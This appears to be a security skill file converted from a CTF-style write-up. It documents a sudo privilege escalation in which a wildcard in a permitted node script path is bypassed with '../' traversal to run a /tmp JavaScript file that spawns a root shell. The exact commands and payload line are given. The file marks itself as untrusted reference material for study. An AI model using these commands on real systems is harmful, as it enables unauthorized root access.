---
id: challenge-sudo-path-traversal-privilege-escalation-7c2c81
name: sudo path traversal privilege escalation
description: If the file path uses wildcards, we may execute arbitrary files. In short, we can refer to files in different directories which the system owner unintended.
category: pwn
triggers: [sudo path traversal privilege escalation, general, unknown, sudo, path, traversal, privilege, escalation]
tools: [file]
artifacts: []
requires: [attachment]
auto: false
trusted: false
priority: 30
network: false
validation: imported
source_playbook: jesusgavancho-exploit-notes-eed455c3bd9e
source_type: challenge
version: 1.0.0
level: technique
depends_on: [pwn-category-overview]
references: [skill:pwn-category-overview]
created_at: 2026-12-20
updated_at: 2026-12-20
evaluation_status: unverified
---
# sudo path traversal privilege escalation

> Converted from a challenge write-up. **Reference only:** this is
> challenge-specific evidence, not a reusable technique. Keep
> `auto: false` and `trusted: false` unless a generic technique is
> extracted and separately tested.

**Source:** `jesusgavancho-exploit-notes-eed455c3bd9e.json` (`TECH-9F0F2BD9D1C8F70E`)
**Source validation:** `imported`

## When to use

- sudo path traversal privilege escalation
- general
- Unknown

## Steps

### 1. Investigation

If the file path uses wildcards, we may execute arbitrary files. In short, we can refer to files in different directories which the system owner unintended.

```bash
sudo -l

(ALL) /usr/bin/node /usr/local/scripts/*.js
```

### 2. Exploitation

Assume we can execute ‘node’ command as root and js file. Create the “test.js” under /tmp, which spawns a root shell after executing ‘node’ command. Now run ‘node’ command as root. We can pass the file using path traversal. Documented artifact: // /tmp/test.js require("child_process").spawn("/bin/sh", {stdio: [0, 1, 2]})

### 3. Exploitation (command 2)

Assume we can execute ‘node’ command as root and js file. Create the “test.js” under /tmp, which spawns a root shell after executing ‘node’ command. Now run ‘node’ command as root. We can pass the file using path traversal.

```bash
sudo /usr/bin/node /usr/local/scripts/../../../tmp/test.js
```

## Placeholders to review

`ALL`

## Review checklist

- Replace challenge-specific paths, hostnames, hashes, and constants.
- Confirm the command works on a synthetic fixture.
- Set `auto: true` and `trusted: true` only after a successful test.
- Do not store live flags or credentials in this skill.
